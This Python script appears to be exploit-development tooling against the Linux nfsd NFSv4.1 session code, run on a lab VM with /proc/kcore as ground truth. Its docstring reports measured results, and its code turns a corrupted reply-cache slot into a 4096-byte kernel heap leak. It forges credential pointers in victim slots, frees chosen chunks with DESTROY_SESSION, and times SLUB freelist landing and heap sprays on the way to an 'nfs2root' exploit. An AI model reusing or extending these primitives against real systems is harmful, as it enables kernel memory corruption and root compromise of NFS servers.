#!/usr/bin/env python3
"""veh2_delve.py -- five EMPIRICAL measurements on inst-2 (ssh 2224, nfsd 2049).

Instrument only: /proc/kcore is the ground truth on this disposable lab VM.
Every headline number is reported twice -- once from kcore and once from the
leak-visible signal (the 4096-byte OOB window produced by replaying a
two-store-armed DRC slot).

M1  ARM-ONLY PERMUTATION MAPPING.  Fresh 12-slot vehicle; for every candidate
    writer w: two-store arm (corrupt_tag(4096) then the 42-byte tag with
    tag[0]=0xfa), then probe every other slot with the only two safe seqid
    candidates (0x00532700 = arm_seqid(status), 0); the slot that answers
    11002/REPLAY_CACHE with a 4096-byte body is succ(w); then disarm through
    w itself (one 64-byte gi=0 tag) and check kcore.  Repeated on 10 vehicles;
    arm counts, pair coverage vs kcore truth, double arm, collateral.
M2  THREE-FORGE VEHICLE.  Per constraints (d <= 0xD80, victims above d+0xC0,
    forge writers neither victims nor d), 3 disjoint victims, distinct fake
    principals, uid 0x12345678, verified field by field from the anchor
    window, disarm, then ONE one-op DESTROY; reply 0 + guest healthy; kcore
    shows exactly the 3 victim chunks freed.  10 trials.
M3  DISARM SUFFICIENCY.  Arm a slot (gi=GROUP_INFO, targ/gss = buffer
    garbage), send the 64-byte disarm tag through its predecessor, verify
    cr_group_info/cr_raw_principal/cr_principal/cr_targ_princ/cr_gss_mech/
    sl_datalen are 0 from kcore, then DESTROY and require reply 0.  10 trials.
M4  SPLIT vs ONE COMPOUND (the LIFO question).  Bait triple A<S<T, 42-slot
    vehicle, 3 forges (T,S,A), disarm, then (a) a one-op DESTROY followed by
    separate OPEN RPCs and (b) ONE compound [SEQUENCE(carrier ct=0),
    DESTROY(vehicle), OPEN(A), OPEN(S), OPEN(T)] -- marker payloads (64-byte
    OPEN owner names) make the landing observable, and the SLUB freelist chain
    is decoded from kcore right after the DESTROY.  OPEN count until A/S/T
    hold their markers, order, repairs, determinism.
M5  KEEPALIVE ON X.  The svc_xprt xpt_users list (svc_xprt+0x1e0), the conn
    chunk and its page before/after a SEQUENCE keepalive for a session created
    on the same socket X, and (control) for the same session from a FRESH
    socket (which does add a conn).

Reused, unmodified: rate_kestrel.py (bait triple, layouts, spray, hunt_conn,
Q3), watch_agent.py (RPC/Ch/Sess, tag builders, gi_try), perm_inst1.py (slot
offsets, map_slots), nfs2root_final.py (compound/SEQUENCE/tag encoders),
kcore.py.  NOTE: perm_inst1.direct_seg() (and therefore rate_kestrel.Finder)
picks *one* PT_LOAD segment; on this boot the direct map is split in two
(0xffff96cb40100000.. and 0xffff96cc40000000..) and the sessions live in the
second one, so this file carries its own multi-segment KFind.

MEASURED on inst-2 (2026-11-28, see veh2_delve.log and veh2_delve_*.json)
  M1  arm-only pairs: one arm buys exactly one pair.  A pair exists only when
      the physical successor (w+0x60) is a slot of the same session: 32/144
      writer slots (22%) for a fresh 12-slot vehicle, 41/42 for a 42-slot
      vehicle that fills a page.  Every in-session successor was identified
      (32/32 and 88/88, 0 wrong, 0 misses) with 21 replays per arm (12 slots)
      and 81 per arm (42 slots).  The OOB copy rewrites the successor's
      sl_seqid to 0x00000000 in 120/120 cases, so the client model must resync
      it or the next store on that slot answers 10063.  Re-arming works 15/15;
      every arm disarmed (gi/prin/raw/targ/gss/datalen 0) and every vehicle was
      then DESTROYed with reply 0.  NO collateral: 0 bytes changed outside
      (w, succ(w)) in 120 arms, 0 unreadable slots.  Blind (no veto) arming in
      the same geometry writes 11-27 bytes into foreign objects, wedges another
      session's slot for good (10063) and makes the kernel log refcount_t
      addition-on-0 / underflow (get|put_group_info on usage 0).
  M2  10/10.  d <= 0xD80 anchor (observed d_off 0x0/0xC0), victims >= 0xC0
      above d, 3 disjoint (w,v) pairs, uid 0x12345678, all eight credential
      fields identical in the anchor window and in kcore; disarm clean; ONE
      one-op DESTROY replies 0; the page diff shows exactly the 3 victims plus
      0-2 kmalloc-64 conn chunks (never a group_info, never garbage).
      Side effect: the arm writer and each forge writer keep a cr_group_info
      that is already freed (4 of 42 slots) -> the DESTROY put_group_info()s
      freed kmalloc-8 chunks (silent; no oops in 10/10).
  M3  10/10.  Armed shape exactly gi=0xfffffe0000000008, targ=0x0001000000000000,
      gss=0x0053270000350000, datalen 4096, flags 0x0e; one 64-byte disarm tag
      through the predecessor zeroes gi/raw/prin/targ/gss/datalen (100%) and
      the DESTROY then replies 0.
  M4  The LIFO chain IS A->S->T: decoding the SLUB freepointer right after the
      one-op DESTROY gives chain[:3] == [A,S,T] in 20/20 (variant a).  Landing
      is a *delay* problem, not an order problem: the freed page only becomes
      the CPU's active slab after 1..48 OPENs (median ~30); 13/20 landed all
      three, 6/20 consecutive (ordinals 1,2,3 / 21,22,23 / 40,41,42), 0
      mis-ordered landings, 6/20 starved (>192 OPENs).  The ONE-compound shape
      is protocol-legal (SEQUENCE 0, DESTROY 0, PUTFH 0, OPEN 0 in 20/20) but
      lands all three from the compound in only 6/20: three OPENs cannot walk
      ~30 allocations.  => the exploit must use the SPLIT shape with a
      budgeted, per-target verified spray.
  M5  A keepalive SEQUENCE for the session already bound to X never adds a
      second conn or xpt_users entry: n_conns 1->1, conn chunk byte-identical
      and xpt_users (svc_xprt+0x1e0) list head identical in 40/40; no 64-byte
      conn alloc/free happens.  A SEQUENCE from a FRESH socket does add a conn
      (1->2, 40/40) and perturbs the page it is allocated from (40/40).

  sudo python3 veh2_delve.py probe            # one arm/forge layout dump
  sudo python3 veh2_delve.py m1 --n 10
  sudo python3 veh2_delve.py m2 --n 10
  sudo python3 veh2_delve.py m3 --n 10
  sudo python3 veh2_delve.py m4 --variant a|b --n 10
  sudo python3 veh2_delve.py m4probe          # per-op status of the compound
  sudo python3 veh2_delve.py m5 --n 10
"""

import argparse
import collections
import json
import os
import socket
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
for _p in (HERE, ROOT):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import nfs2root_final as F                                       # noqa: E402
import watch_agent as W                                          # noqa: E402
import perm_inst1 as P                                           # noqa: E402
import rate_kestrel as RK                                        # noqa: E402
from kcore import KCore                                          # noqa: E402

SLOT, CHUNK, PAGE, DATALEN = 0x60, 0x40, 0x1000, 4096
NG = 14
PRIME_UID = 4242
UID_FORGE = 0x12345678
MARKSEQ = 0x00532700          # arm_seqid(10067): sl_seqid the copy leaves
REPLAY_CACHE = 11002
XPT_USERS = 0x1E0
GROUP_INFO = P.GROUP_INFO
ARM_MAX_OFF = 0xD80           # d must stay mid-page (M2 constraint)
VICTIM_MIN_GAP = 0xC0         # victims strictly above d+0xC0
DIRECT_LO, DIRECT_HI = 0xFFFF800000000000, 0xFFFFC90000000000

LOG = []


def L(msg=""):
    print(msg, flush=True)
    LOG.append(msg)


def q64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def q32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def hx(v):
    return None if v is None else "%#x" % v


def _js(o):
    if isinstance(o, (bytes, bytearray)):
        return bytes(o).hex()
    if isinstance(o, W.Sess):
        return o.sid.hex()
    return repr(o)


def wilson(k, n, z=1.96):
    if not n:
        return (0.0, 0.0, 0.0)
    p = k / n
    d = 1 + z * z / n
    c = (p + z * z / (2 * n)) / d
    h = z * ((p * (1 - p) / n + z * z / (4 * n * n)) ** 0.5) / d
    return (p, max(0.0, c - h), min(1.0, c + h))


def pct(k, n):
    p, lo, hi = wilson(k, n)
    return "%d/%d = %5.1f%% [%4.1f,%5.1f]" % (k, n, 100 * p, 100 * lo, 100 * hi)


# --------------------------------------------------------------- kcore oracle
class KFind:
    """session lookup by 16-byte sessionid over EVERY PT_LOAD segment that can
    hold slab memory (this boot's direct map is split in two, so a single
    direct_seg() misses half of it)."""

    def __init__(self, kc):
        self.kc = kc
        self.segs = sorted([s for s in kc.segs
                            if DIRECT_LO <= s[0] < DIRECT_HI
                            and (s[1] - s[0]) <= (8 << 30)],
                           key=lambda s: -s[0])
        self.last = None
        self.full_scans = 0
        self.full_secs = 0.0

    def _scan(self, needle, a, b):
        for lo, hi, off in self.segs:
            x, y = max(a, lo), min(b, hi)
            addr = x
            while addr < y:
                n = min(1 << 25, y - addr)
                try:
                    self.kc.f.seek(off + (addr - lo))
                    d = self.kc.f.read(n)
                except OSError:
                    addr += n
                    continue
                i = d.find(needle)
                while i >= 0:
                    yield addr + i
                    i = d.find(needle, i + 1)
                addr += n

    def _check(self, va, sid, nslots):
        cand = va - P.SE_SESSIONID
        if cand < DIRECT_LO:
            return None
        try:
            arr = self.kc.read(cand + P.SE_SLOTS, 8 * nslots)
            ptrs = struct.unpack("<%dQ" % nslots, arr)
            nxt = q64(self.kc.read(cand + P.SE_CONNS, 8), 0)
            cl = q64(self.kc.read(cand + 0x30, 8), 0)
        except (ValueError, struct.error):
            return None
        if not all(DIRECT_LO <= q < 0xFFFFD00000000000 for q in ptrs):
            return None
        if not (DIRECT_LO <= cl < 0xFFFFD00000000000):
            return None
        if not (nxt == cand + P.SE_CONNS or
                DIRECT_LO <= nxt < 0xFFFFD00000000000):
            return None
        return cand

    def find(self, sid, nslots=42):
        if self.last:
            for va in self._scan(sid, self.last - 0x04000000,
                                 self.last + 0x04000000):
                c = self._check(va, sid, nslots)
                if c:
                    self.last = c
                    return c
        t0 = time.time()
        self.full_scans += 1
        for va in self._scan(sid, DIRECT_LO, DIRECT_HI):
            c = self._check(va, sid, nslots)
            if c:
                self.last = c
                self.full_secs += time.time() - t0
                return c
        return None


def slots_of(lab, s):
    sess = lab.finder.find(s.sid, s.n)
    if not sess:
        raise RuntimeError("session %s not in kcore" % s.sid.hex())
    m = P.map_slots(lab.kc, sess, s.n)
    for i, x in enumerate(m):
        x["i"] = i
    return sess, m


def sv(x):
    """compact slot view (kcore ground truth)"""
    return dict(i=x.get("i"), addr=hx(x["addr"]), off=hx(x["off"]),
                seqid=hx(x["seqid"]), status=hx(x["status"]),
                uid=hx(x["uid"]), gid=hx(x["gid"]), gi=hx(x["gi"]),
                flavor=x["flavor"], rawp=hx(x["rawp"]), prin=hx(x["prin"]),
                targ=hx(x["targ"]), gss=hx(x["gss"]),
                datalen=x["datalen"], opcnt=x["opcnt"], flags=hx(x["flags"]))


def st_seq(ch, s, i, tag=b"", cachethis=0, flavor=F.AUTH_NULL, cr=None):
    """one SEQUENCE store (same bookkeeping as rate_kestrel.st_seq)"""
    q = (s.seq[i] or 0) + 1
    F.CRED[0] = cr
    try:
        st = ch.seq(s.sid, q, cachethis, i, tag, flavor)
    finally:
        F.CRED[0] = None
    if st in (0, 10067, 11002):
        s.seq[i] = q
        s.safe[i] = True
    return st


def arm(ch, s, w):
    """THE two-store arm: corrupt_tag(4096) then the 42-byte tag tag[0]=0xfa."""
    st1 = st_seq(ch, s, w, F.corrupt_tag(DATALEN), 1)
    st2 = st_seq(ch, s, w, F.short_tag(GROUP_INFO), 1)
    return st1, st2


def replay(ch, s, t_i, q):
    """replay slot t_i with seqid q; returns (status, blob>=4096B or None, len)"""
    st = ch.seq(s.sid, q, 1, t_i)
    full = getattr(ch.nf, "full", None)
    n = len(full) if full else 0
    return st, (full[-DATALEN:] if n >= DATALEN else None), n


def untag(ch, s, w):
    """disarm through the writer w (one 64-byte cred-free tag)"""
    try:
        return st_seq(ch, s, w, W.Ch.disarm_tag(), 1)
    except (OSError, RuntimeError) as exc:
        return repr(exc)


def gi_state(kc, gi):
    """(verdict, detail): verdict True = releaseable by put_group_info,
    False = would #PF/kfree-garbage, None = kcore cannot tell."""
    if gi == 0:
        return True, "zero"
    seg = next((x for x in kc.segs if x[0] <= gi and gi + 8 <= x[1]), None)
    if seg is None:
        inside = [x for x in kc.segs if x[0] <= gi < x[1]]
        return None, ("outside every PT_LOAD" if not inside else
                      "straddles a segment end")
    try:
        usage, ng = struct.unpack("<iI", kc.read(gi, 8))
    except (ValueError, OSError) as exc:
        return None, "read failed: %r" % (exc,)
    return (1 <= usage <= 0x100000 and ng == 0,
            "usage=%d ngroups=%d" % (usage, ng))


def cred_safe_gi(kc, gi):
    v, _ = gi_state(kc, gi)
    return bool(v)


def gi_census(lab, m, skip=()):
    """how many slots hold a releaseable / dangling / unverifiable group_info"""
    c = collections.Counter()
    bad = []
    for x in m:
        if x.get("i") in skip:
            continue
        v, why = gi_state(lab.kc, x["gi"])
        k = "zero" if v and why == "zero" else (
            "live" if v else ("dangling" if v is False else "unknown"))
        c[k] += 1
        if v is False:
            bad.append((x.get("i"), hx(x["gi"]), why))
    return dict(counts=dict(c), bad=bad[:6])

def veh_clean(lab, m, skip=(), unk=None):
    """slots that are NOT destroy-safe (a session destroy frees every cred).
    `unk` (a list) collects the gi pointers kcore cannot judge."""
    bad = []
    for x in m:
        if x.get("i") in skip:
            continue
        v, why = gi_state(lab.kc, x["gi"])
        if v is False:
            bad.append((x.get("i"), "gi", hx(x["gi"]), why))
        elif v is None and unk is not None:
            unk.append((x.get("i"), hx(x["gi"]), why))
        if x["rawp"] or x["prin"] or x["targ"] or x["gss"]:
            bad.append((x.get("i"), "ptr", hx(x["prin"])))
    return bad


# --------------------------------------------------------------------- lab
class Lab:
    def __init__(self, a):
        self.a = a
        self.hunt = int(getattr(a, "hunt", 96) or 96)
        self.kc = KCore()
        self.finder = KFind(self.kc)
        self.rpc = 0
        self.uidc = 400000
        self.t0 = time.time()
        _orig = W.RPC.call

        def counting(self_, body, flavor=F.AUTH_NULL):
            self.rpc += 1
            return _orig(self_, body, flavor)
        W.RPC.call = counting
        self.ch = W.Ch(a.host, a.port, xcheck=True)
        self.ch.carrier = self.ch.create_session(4)
        self.ch.reclaim(self.ch.carrier)
        self.ch.opensid = self.ch.create_session(4)
        W.setup_export(self.ch)
        L("[P0] up %.0fs carrier=%s opensid=%s segs=%d"
          % (time.time() - self.t0, self.ch.carrier.hex()[:16],
             self.ch.opensid.hex()[:16], len(self.finder.segs)))

    def health(self, why=""):
        """liveness: carrier SEQUENCE, else a fresh CREATE_SESSION+DESTROY (a
        clobbered carrier slot answers SEQ_MISORDERED for ever, which is not a
        dead guest)."""
        try:
            st = self.ch.seq(self.ch.carrier, self.ch.carrier_seq(), 0, 0)
            if st in (0, 10067):
                return dict(ok=True, st=st, why=why, via="carrier")
        except (OSError, RuntimeError) as exc:
            return dict(ok=False, err=repr(exc), why=why)
        try:
            sid = self.ch.create_session(1)
            self.ch.destroy(sid)
            return dict(ok=True, st="fresh-session", why=why, via="session",
                        carrier_st=st)
        except (OSError, RuntimeError) as exc:
            return dict(ok=False, err=repr(exc), why=why, carrier_st=st)

    def oops(self):
        bad = [x for x in W.dmesg()
               if ("BUG:" in x or "Oops" in x or "general protection" in x
                   or "kernel NULL" in x or "RIP:" in x)]
        return bad[-4:]

    def veh(self, n=12, pass2=False):
        """dedicated vehicle: AUTH_NULL cachethis=0 (empty tag) on every slot
        -> no OOB copy, slot cred = {uid/gid 0xffffffff, gi=groups_alloc(0),
        flavor 0, principals NULL}; optional AUTH_UNIX pass (distinct uids)."""
        ch = self.ch
        uid0 = self.uidc
        self.uidc += n + 8
        s = ch.new_session(n, ngids=0, uid0=uid0, prime=False)
        s.uid0 = uid0
        ok = [st_seq(ch, s, i, b"", 0, F.AUTH_NULL) for i in range(n)]
        if pass2:
            for i in range(n):
                st_seq(ch, s, i, b"", 0, F.AUTH_UNIX,
                       (uid0 + i, [], b"v%04d" % (i & 0xFFFF)))
        sess, m = slots_of(self, s)
        return s, sess, m

    def bait(self):
        b = RK.bait_triple(self)
        return b if b and b.get("ok") else None


# ------------------------------------------------------- anchor/pair planning
def anchor_plan(m, need=3):
    """pick the arm writer d (off <= 0xD80) + t=d+0x60 + `need` DISJOINT
    (writer, victim) pairs at consecutive addresses, every victim above
    d+0xC0 and inside t's kmalloc-96 page (so the 4096-byte window shows it).
    Writers are never victims and never d."""
    by = {x["addr"]: x for x in m}
    best = None
    for x in sorted(m, key=lambda y: y["off"]):
        if x["off"] > ARM_MAX_OFF:
            continue
        t = by.get(x["addr"] + SLOT)
        if not t or not cred_safe_gi_none(t):
            continue
        page_end = (x["addr"] & ~0xFFF) + PAGE
        above = sorted([z for z in m
                        if t["addr"] < z["addr"] < page_end],
                       key=lambda z: z["addr"])
        pairs, used = [], {x["i"], t["i"]}
        for y in above:
            z = by.get(y["addr"] + SLOT)
            if not z or z["addr"] >= page_end:
                continue
            if y["i"] in used or z["i"] in used:
                continue
            if z["addr"] <= x["addr"] + VICTIM_MIN_GAP:
                continue
            pairs.append((y, z))
            used.update((y["i"], z["i"]))
        if not pairs:
            continue
        cand = dict(w=x, t=t, pairs=pairs[:need], n_avail=len(pairs))
        key = (min(len(cand["pairs"]), need), -x["off"], len(above))
        if best is None or key > best[0]:
            best = (key, cand)
    return None if best is None else best[1]


def cred_safe_gi_none(t):
    """the armed successor must be a vehicle slot with a releaseable cred"""
    return t["rawp"] == 0 and t["prin"] == 0 and t["targ"] == 0 and \
        t["gss"] == 0


def blob_off(t_addr, victim_addr):
    """blob offset of a victim slot: the window starts at t+0x47"""
    return victim_addr - (t_addr + 0x47)


def leak_view(blob, off):
    if off < 0 or off + CHUNK > len(blob):
        return None
    return RK.chunk_view(blob, off)


def leak_pass(v, uid, tgt):
    return (v["prin"] == tgt and v["gi"] == 0 and v["rawp"] == 0
            and v["targ"] == 0 and v["gss"] == 0 and v["flags"] == 0x0E
            and v["datalen"] == 0 and v["uid"] == uid)


# ------------------------------------------------------------------ M1
def m1_vehicle(lab, n=12, blind=False):
    ch = lab.ch
    t0 = time.time()
    s, sess, m = lab.veh(n)
    by = {x["addr"]: x for x in m}
    truth = {}
    for x in m:
        y = by.get(x["addr"] + SLOT)
        truth[x["i"]] = y["i"] if y else None
    pre = {x["i"]: x["raw"] for x in m}
    pages = collections.Counter(x["page"] for x in m)
    row = dict(sid=s.sid.hex(), n=n, pages={hx(p): c for p, c in pages.items()},
               in_session_succ=sum(1 for v in truth.values() if v is not None),
               arms=[], pairs={}, truth={str(k): v for k, v in truth.items()})
    armed_alive = None
    aborted = None
    for w in range(n):
        x = m[w]
        succ_addr = x["addr"] + SLOT
        t = by.get(succ_addr)
        guarded = t is not None and cred_safe_gi_none(t)
        if not blind and not guarded:
            row["arms"].append(dict(
                w=w, skipped=("succ is another object" if t is None else
                              "succ is a vehicle slot with non-zero "
                              "prin/raw/targ/gss"),
                succ_in_session=(t is not None),
                succ=(None if t is None else dict(i=t["i"], off=hx(t["off"]),
                                                 flags=hx(t["flags"]),
                                                 seqid=hx(t["seqid"]),
                                                 prin=hx(t["prin"]),
                                                 rawp=hx(t["rawp"]),
                                                 targ=hx(t["targ"]),
                                                 gss=hx(t["gss"])))))
            continue
        st1, st2 = arm(ch, s, w)
        if st1 != 0 or st2 not in (0, 10067):
            row["arms"].append(dict(w=w, st1=st1, st2=st2, err="store"))
            res = untag(ch, s, w)
            row["arms"][-1]["disarm_early"] = res
            continue
        hits, probes = [], 0
        for k in range(n):
            if k == w:
                continue
            for q in (MARKSEQ, 0):
                st, blob, ln = replay(ch, s, k, q)
                probes += 1
                if st == REPLAY_CACHE and blob is not None:
                    hits.append(dict(k=k, q=hx(q), st=st, len=ln))
                    break
        ds = untag(ch, s, w)
        # kcore after disarm
        unread = []
        # the OOB copy rewrote succ's sl_seqid: resync the client model or a
        # later store on that slot answers 10063 (SEQ_MISORDERED)
        seq_fix = None
        try:
            post = P.read_slot(lab.kc, succ_addr) if t is not None else None
        except (ValueError, struct.error):
            post = None
            unread.append(succ_addr)
        if post is not None:
            seq_fix = post["seqid"]
            s.seq[t["i"]] = post["seqid"]
        clean_dis = bool(post and post["gi"] == 0 and post["rawp"] == 0
                         and post["prin"] == 0 and post["targ"] == 0
                         and post["gss"] == 0 and post["datalen"] == 0)
        coll = []
        snap = {}
        for y in m:
            try:
                now = P.read_slot(lab.kc, y["addr"])["raw"]
            except (ValueError, struct.error):
                unread.append(y["addr"])
                snap[y["i"]] = pre.get(y["i"])
                continue
            snap[y["i"]] = now
            if y["i"] in (w, truth.get(w)):
                continue
            if now != pre.get(y["i"]):
                coll.append(y["i"])
        pre = snap
        got = [h["k"] for h in hits]
        row["arms"].append(dict(
            w=w, st1=st1, st2=st2, probes=probes, hits=got, truth=truth[w],
            ok=(got == [truth[w]]) if guarded else None,
            disarm=ds, armed_after=(dict(gi=hx(post["gi"]), uid=hx(post["uid"]),
                                         prin=hx(post["prin"]),
                                         targ=hx(post["targ"]),
                                         gss=hx(post["gss"]),
                                         datalen=post["datalen"],
                                         flags=hx(post["flags"]))
                                    if post else None),
            collateral=coll, disarmed_clean=clean_dis, unreadable=unread,
            succ_seqid_after=hx(seq_fix)))
        if got and not guarded:
            row["blind_hit"] = got
    # every pair we believe in, from arms only
    for r in row["arms"]:
        for k in r.get("hits") or []:
            row["pairs"][str(r["w"])] = k
    # how many slots' successors are identified, and how many are right
    ided = len(row["pairs"])
    right = sum(1 for w, k in row["pairs"].items() if truth[int(w)] == k)
    row["identified"] = ided
    row["identified_right"] = right
    row["coverage_of_mappable"] = ("%d/%d" % (right, row["in_session_succ"]))
    # second arm of the same writer (is it possible?)
    if not blind:
        w2 = next((r["w"] for r in row["arms"] if r.get("ok")), None)
        if w2 is not None:
            st1, st2 = arm(ch, s, w2)
            hits = []
            for k in range(n):
                if k == w2:
                    continue
                for q in (MARKSEQ, 0):
                    st, blob, ln = replay(ch, s, k, q)
                    if st == REPLAY_CACHE and blob is not None:
                        hits.append(k)
                        break
            ds2 = untag(ch, s, w2)
            t2 = by.get(m[w2]["addr"] + SLOT)
            if t2 is not None:
                s.seq[t2["i"]] = P.read_slot(lab.kc, t2["addr"])["seqid"]
            row["rearm"] = dict(w=w2, st1=st1, st2=st2, hits=hits,
                                truth=truth[w2], same=(hits == [truth[w2]]),
                                disarm=ds2)
    row["clean_after"] = veh_clean(lab, [P.read_slot(lab.kc, y["addr"])
                                         for y in m])[:4]
    # destroy only when every arm was disarmed (proves M3-style sufficiency)
    if not blind and all(r.get("disarm") == 0 for r in row["arms"]
                         if "disarm" in r):
        row["destroy"] = ch.destroy(s.sid)
    else:
        row["destroy"] = "skipped"
    row["health"] = lab.health("m1")
    row["secs"] = round(time.time() - t0, 2)
    row["rpc"] = lab.rpc
    return row


def mode_m1(a):
    lab = Lab(a)
    out = dict(vehicles=[])
    for i in range(a.n):
        r = m1_vehicle(lab, a.slots, blind=bool(a.blind))
        r["i"] = i
        out["vehicles"].append(r)
        L("[m1 %02d] n=%d pages=%s succ_in_session=%d identified=%d right=%d "
          "(%s) rearm=%s destroy=%s %s %ss"
          % (i, r["n"], list(r["pages"].values()), r["in_session_succ"],
             r["identified"], r["identified_right"],
             r["coverage_of_mappable"],
             (r.get("rearm") or {}).get("same"), r["destroy"],
             ("coll=%d" % sum(len(x.get("collateral") or [])
                              for x in r["arms"])), r.get("secs")))
        _save(a, out)
        if not r["health"]["ok"]:
            L("[m1] guest unhealthy after vehicle %d: %s" % (i, r["health"]))
            break
    ag = [x for v in out["vehicles"] for x in v["arms"] if "hits" in x]
    ok = [x for x in ag if x.get("ok")]
    L("[m1] arms=%d correct=%d wrong=%d nohit=%d skipped=%d"
      % (len(ag), len(ok), sum(1 for x in ag if x.get("hits") and not x["ok"]),
         sum(1 for x in ag if not x.get("hits")),
         sum(len(v["arms"]) - len([x for x in v["arms"] if "hits" in x])
             for v in out["vehicles"])))
    L("[m1] identified slots %s" % pct(sum(v["identified_right"]
                                           for v in out["vehicles"]),
                                       sum(v["in_session_succ"]
                                           for v in out["vehicles"])))
    return out


# ------------------------------------------------------------------ M2
def m2_trial(lab, i, taglen=64):
    ch = lab.ch
    t0 = time.time()
    out = dict(i=i, taglen=taglen)
    b = None
    for _ in range(4):
        b = lab.bait()
        if b:
            break
    if not b:
        out["err"] = "no bait triple"
        out["secs"] = round(time.time() - t0, 2)
        return out
    A, S, T = b["A"], b["S"], b["T"]
    out["bait"] = dict(page=hx(b["page"]), run=b["run"],
                       A=hx(A), S=hx(S), T=hx(T), owners=b["owners"])
    v = None
    an = None
    for att in range(6):
        s, sess, m = lab.veh(42)
        an = anchor_plan(m, 3)
        if an and len(an["pairs"]) >= 3:
            v = dict(s=s, sess=sess, m=m)
            break
        try:
            ch.destroy(s.sid)
        except (OSError, RuntimeError):
            pass
    out["vehicle_attempts"] = att + 1
    if v is not None:
        out["gi_census_after_prime"] = gi_census(lab, v["m"])
    if v is None:
        out["err"] = "no vehicle offers 3 disjoint (w,v) pairs above d+0xC0"
        out["secs"] = round(time.time() - t0, 2)
        return out
    s, sess, m = v["s"], v["sess"], v["m"]
    d, t = an["w"], an["t"]
    out["anchor"] = dict(d=d["i"], d_off=hx(d["off"]), t=t["i"],
                         t_off=hx(t["off"]), t_addr=hx(t["addr"]),
                         pairs=[(p[0]["i"], p[1]["i"], hx(p[1]["off"]))
                                for p in an["pairs"]],
                         n_avail=an["n_avail"])
    # 2-store arm on d
    st1, st2 = arm(ch, s, d["i"])
    tnow = P.read_slot(lab.kc, t["addr"])
    armed_ok = (tnow["seqid"] == MARKSEQ and tnow["gi"] == GROUP_INFO
                and tnow["datalen"] == DATALEN and tnow["flags"] == 0x0E)
    out["arm"] = dict(st1=st1, st2=st2, armed=armed_ok, slot=sv(tnow))
    if not armed_ok:
        out["err"] = "arm fields"
        untag(ch, s, d["i"])
        return out
    q = tnow["seqid"]
    st, blob, ln = replay(ch, s, t["i"], q)
    out["window"] = dict(status=st, len=ln, blob=blob is not None)
    steps = [("arm", gi_census(lab, m))]
    if blob is None:
        out["err"] = "no window"
        untag(ch, s, d["i"])
        return out
    # 3 forges, victims in DESCENDING address order (free order T,S,A)
    tgt_list = sorted([(k, addr) for k, addr in
                       (("T", T), ("S", S), ("A", A))], key=lambda z: -z[1])
    pairs = sorted(an["pairs"], key=lambda p: p[1]["i"])      # ascending dst
    plan, fields = [], []
    for (src, dst), (kind, tgt) in zip(pairs, tgt_list):
        tg = W.Ch.forge_tag(tgt, uid=UID_FORGE)
        stf = st_seq(ch, s, src["i"], tg, 1)
        st2b, blob2, _ln2 = replay(ch, s, t["i"], q)
        off = blob_off(t["addr"], dst["addr"])
        lv = leak_view(blob2, off) if blob2 else None
        kcsl = P.read_slot(lab.kc, dst["addr"])
        ok = bool(lv and leak_pass(lv, UID_FORGE, tgt)
                  and kcsl["uid"] == UID_FORGE and kcsl["prin"] == tgt
                  and kcsl["gi"] == 0 and kcsl["rawp"] == 0
                  and kcsl["targ"] == 0 and kcsl["gss"] == 0
                  and kcsl["flags"] == 0x0E and kcsl["datalen"] == 0)
        plan.append(dict(kind=kind, src=src["i"], dst=dst["i"],
                         addr=hx(dst["addr"]), target=hx(tgt), st=stf, ok=ok))
        fields.append(dict(kind=kind, off=hx(off), pass_=ok,
                           leak=dict(uid=hx(lv["uid"]) if lv else None,
                                     prin=hx(lv["prin"]) if lv else None,
                                     gi=hx(lv["gi"]) if lv else None,
                                     rawp=hx(lv["rawp"]) if lv else None,
                                     targ=hx(lv["targ"]) if lv else None,
                                     gss=hx(lv["gss"]) if lv else None,
                                     flags=hx(lv["flags"]) if lv else None,
                                     datalen=lv["datalen"] if lv else None),
                           kc=dict(uid=hx(kcsl["uid"]), prin=hx(kcsl["prin"]),
                                   gi=hx(kcsl["gi"]), rawp=hx(kcsl["rawp"]),
                                   targ=hx(kcsl["targ"]), gss=hx(kcsl["gss"]),
                                   flags=hx(kcsl["flags"]),
                                   datalen=kcsl["datalen"])))
        steps.append(("forge_%s" % kind, gi_census(lab, m)))
    out["gi_steps"] = steps
    out["forges"] = plan
    out["fields"] = fields
    if not all(p["ok"] for p in plan):
        out["err"] = "forge verify"
        for p in plan:          # defuse: re-forge the same dsts clean
            try:
                st_seq(ch, s, p["src"], W.Ch.forge_tag(0, uid=p["dst"]), 1)
            except (OSError, RuntimeError):
                pass
        untag(ch, s, d["i"])
        return out
    # disarm and verify the armed slot from kcore
    ds = untag(ch, s, d["i"])
    post = P.read_slot(lab.kc, t["addr"])
    out["disarm"] = dict(st=ds, slot=sv(post),
                         clean=(post["gi"] == 0 and post["rawp"] == 0
                                and post["prin"] == 0 and post["targ"] == 0
                                and post["gss"] == 0 and post["datalen"] == 0))
    unk = []
    sk = {p["dst"] for p in plan}
    out["safe_bad"] = [x for x in veh_clean(lab, m, skip=sk, unk=unk)
                       if x[1] != "gi"][:4]
    out["gi_census_after_forge"] = gi_census(lab, m, skip=sk)
    out["gi_unverifiable"] = unk[:6]
    if not out["disarm"]["clean"] or out["safe_bad"]:
        out["err"] = "disarm/vehicle unsafe -> no DESTROY"
        return out
    out["gi_census_after_disarm"] = gi_census(lab, m, skip=sk)
    out.setdefault("gi_steps", []).append(("disarm", gi_census(lab, m)))
    # page diff on the bait page: exactly 3 freed chunks, nothing else
    pg = b["page"]
    before = lab.kc.read(pg, PAGE)
    tgts = [p["target"] for p in plan]
    vconns = []
    try:
        vconns = RK.sess_conns(lab.kc, v["sess"])
    except (ValueError, IndexError):
        pass
    out["vconn"] = [hx(x) for x in vconns[:3]]
    t_d = time.time()
    rep = ch.destroy(s.sid)
    t_done = time.time()
    time.sleep(0.03)
    after = lab.kc.read(pg, PAGE)
    out["destroy"] = dict(st=rep, secs=round(t_done - t_d, 3))
    changed = [c for c in range(PAGE // CHUNK)
               if before[c * CHUNK:(c + 1) * CHUNK] != after[c * CHUNK:(c + 1) * CHUNK]]
    wanthit = sorted(set((int(x, 16) - pg) // CHUNK for x in tgts))
    vch = sorted((x - pg) // CHUNK for x in vconns if pg <= x < pg + PAGE)
    bidx = {(x["gi"] - pg) // CHUNK for x in b["m"] if pg <= x["gi"] < pg + PAGE}
    kinds = {}
    for c in changed:
        o = c * CHUNK
        bef = before[o:o + CHUNK]
        g = W.gi_try(bef, 0, {b["s"].gid0: "v"})
        conn = W.conn_rec(bef, 0)
